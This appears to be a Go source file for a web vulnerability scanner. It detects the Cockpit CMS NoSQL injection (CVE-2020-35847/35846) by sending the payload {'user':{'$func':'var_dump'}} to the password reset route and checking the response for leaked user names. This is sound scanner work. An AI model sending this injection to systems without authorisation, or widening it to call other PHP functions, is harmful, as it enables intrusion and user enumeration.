package apps

import (
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Cockpit{}) }

const ruleCockpitFunc = "app.cockpit.cve-2020-35847"

// cockpitDump is var_dump's output for a string: a user's name.
var cockpitDump = regexp.MustCompile(`string\(\d+\) "[^"]*"`)

// Cockpit checks Cockpit CMS for CVE-2020-35847 (and CVE-2020-35846, the
// same flaw at /auth/check; before 0.11.2): the password reset route
// passes the user it's sent to MongoLite as a query, operators included,
// and MongoLite's $func calls any PHP function on each user's name, for
// anyone.
//
// On Cockpit (its sign-in page), it asks /auth/requestreset for the user
// {"$func": "var_dump"}: var_dump's output (a user's name) in the answer
// is the finding. var_dump only prints; nothing is reset (no user matches
// a function's result). 0.11.2 refuses functions it doesn't allow.
type Cockpit struct{}

func (Cockpit) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.cockpit",
		Name: "Cockpit CMS NoSQL injection calling PHP functions (CVE-2020-35847, CVE-2020-35846)",
		Description: "On Cockpit, asks the password reset route for the user {\"$func\": \"var_dump\"}: var_dump's output " +
			"means anyone calls PHP functions (and reads users) through MongoLite's operators.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "cockpit", "php", "nosqli"},
		Rules:         []string{ruleCockpitFunc},
	}
}

func (Cockpit) Run(ctx context.Context, env *engine.Env) error {
	var bases []string
	for _, ex := range pages(env) {
		if !strings.Contains(strings.ToLower(string(ex.Body)), "cockpit") {
			continue
		}
		p := ex.Request.URL.Path
		if i := strings.Index(p, "auth/"); i >= 0 {
			p = p[:i]
		} else {
			p = p[:strings.LastIndexByte(p, '/')+1]
		}
		if !contains(bases, p) {
			bases = append(bases, p)
		}
	}
	for _, base := range bases {
		reset := env.Target.ResolveReference(&url.URL{Path: base + "auth/requestreset"}).String()
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, reset, strings.NewReader(`{"user":{"$func":"var_dump"}}`))
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", "application/json")
		ex, err := env.HTTP.Do(req)
		if err != nil {
			continue
		}
		m := cockpitDump.Find(ex.Body)
		if m == nil {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = `{"user":{"$func":"var_dump"}}`
		ev.Highlight = string(m)
		ev.Data = map[string]string{"shown": "the password reset route called var_dump on each user's name through " +
			"MongoLite's $func operator (its output is in the answer)"}
		env.Emit(finding.Finding{RuleID: ruleCockpitFunc, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: reset, Method: http.MethodPost, Parameter: "user", ParameterIn: "body"}, Evidence: ev})
		return nil
	}
	return nil
}
